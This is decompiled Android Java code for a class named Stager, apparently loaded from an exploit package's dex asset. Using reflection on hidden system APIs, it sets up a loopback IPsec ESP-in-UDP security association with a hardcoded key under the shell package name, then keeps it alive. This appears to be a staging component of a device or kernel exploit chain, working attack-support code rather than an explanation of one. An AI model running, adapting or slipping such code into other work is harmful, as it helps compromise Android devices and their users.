package q3;

import android.os.Binder;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationTargetException;

/* JADX INFO: loaded from: assets/fugu/e2e.dex */
public class Stager {
    static Object svc;

    static Class<?> C(String str) throws Exception {
        return Class.forName(str);
    }

    static Object call(String str, Class<?>[] clsArr, Object... objArr) throws Exception {
        try {
            return C("android.net.IIpSecService").getMethod(str, clsArr).invoke(svc, objArr);
        } catch (InvocationTargetException e2) {
            throw new RuntimeException(str + " -> " + e2.getCause());
        }
    }

    static int fi(Object obj, String str) throws Exception {
        Field declaredField = obj.getClass().getDeclaredField(str);
        declaredField.setAccessible(true);
        return declaredField.getInt(obj);
    }

    public static void main(String[] strArr) throws Exception {
        byte[] bArr = new byte[20];
        for (int i2 = 0; i2 < 20; i2++) {
            bArr[i2] = (byte) (i2 + 65);
        }
        int i3 = strArr.length > 0 ? Integer.parseInt(strArr[0]) : 600;
        svc = C("android.net.IIpSecService$Stub").getMethod("asInterface", C("android.os.IBinder")).invoke(null, C("android.os.ServiceManager").getMethod("getService", String.class).invoke(null, "ipsec"));
        Class<?> clsC = C("android.os.IBinder");
        Binder binder = new Binder();
        Object objCall = call("openUdpEncapsulationSocket", new Class[]{Integer.TYPE, clsC}, 0, binder);
        int iFi = fi(objCall, "resourceId");
        int iFi2 = fi(objCall, "port");
        Object objCall2 = call("allocateSecurityParameterIndex", new Class[]{String.class, Integer.TYPE, clsC}, "127.0.0.1", -559038960, binder);
        int iFi3 = fi(objCall2, "resourceId");
        int iFi4 = fi(objCall2, "spi");
        Object objNewInstance = C("android.net.IpSecAlgorithm").getConstructor(String.class, byte[].class, Integer.TYPE).newInstance("rfc4106(gcm(aes))", bArr, 128);
        Class<?> clsC2 = C("android.net.IpSecConfig");
        Object objNewInstance2 = clsC2.getDeclaredConstructor(new Class[0]).newInstance(new Object[0]);
        clsC2.getMethod("setMode", Integer.TYPE).invoke(objNewInstance2, 0);
        clsC2.getMethod("setSourceAddress", String.class).invoke(objNewInstance2, "127.0.0.1");
        clsC2.getMethod("setDestinationAddress", String.class).invoke(objNewInstance2, "127.0.0.1");
        clsC2.getMethod("setSpiResourceId", Integer.TYPE).invoke(objNewInstance2, Integer.valueOf(iFi3));
        clsC2.getMethod("setEncapType", Integer.TYPE).invoke(objNewInstance2, 2);
        clsC2.getMethod("setEncapSocketResourceId", Integer.TYPE).invoke(objNewInstance2, Integer.valueOf(iFi));
        clsC2.getMethod("setEncapRemotePort", Integer.TYPE).invoke(objNewInstance2, Integer.valueOf(iFi2));
        clsC2.getMethod("setAuthenticatedEncryption", C("android.net.IpSecAlgorithm")).invoke(objNewInstance2, objNewInstance);
        System.out.println("SA status=" + fi(call("createTransform", new Class[]{clsC2, clsC, String.class}, objNewInstance2, binder, "com.android.shell"), "status") + " spi=0x" + Integer.toHexString(iFi4));
        System.out.println("ENCAPPORT=" + iFi2);
        System.out.flush();
        Thread.sleep(((long) i3) * 1000);
    }
}
